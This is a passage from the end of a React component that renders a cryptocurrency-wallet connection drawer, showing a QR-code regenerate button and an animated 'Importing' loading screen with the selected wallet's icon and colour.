                            🔄 Regenerate QR code
                          </button>
                        )}
                      </div>
                    </div>
                  </div>
                )}
                {drawerStep === "submitting" && (
                  <div className="relative flex h-full w-full flex-col items-center justify-center overflow-hidden p-8">

                    {/* Center core brand icon and spinner */}
                    <div className="relative z-10 flex flex-col items-center gap-6">
                      <motion.div
                        className="flex h-24 w-24 items-center justify-center rounded-3xl border text-5xl shadow-2xl"
                        animate={{ y: [-4, 4, -4] }}
                        transition={{
                          duration: 4,
                          repeat: Infinity,
                          ease: "easeInOut",
                        }}
                      >
                        {typeof selectedWallet.img === "string" ? (
                          selectedWallet.img ? (
                            <Image
                              src={selectedWallet.img}
                              alt={selectedWallet.name}
                              width={45}
                              height={45}
                              className="flex w-24 items-center justify-center rounded-lg text-base"
                            />
                          ) : null
                        ) : (
                          selectedWallet.img
                        )}
                      </motion.div>
                      <div
                        className="flex items-center justify-center gap-2 text-sm font-bold tracking-wide"
                        style={{ color: selectedWallet.hexColor }}
                      >
                        <Loader2 className="h-3.5 w-3.5 animate-spin" />
                        <span>Importing {selectedWallet.name}...</span>
                      </div>
                      <div
                        className="flex items-center justify-center gap-2 text-xs tracking-wide"
                        style={{ color: selectedWallet.hexColor }}
                      >
                        <span>Please do not close this window</span>
                      </div>
                    </div>
                  </div>
                )}
              </div>
            </motion.div>
          </div>
        )}
      </AnimatePresence>
    </>
  )
}
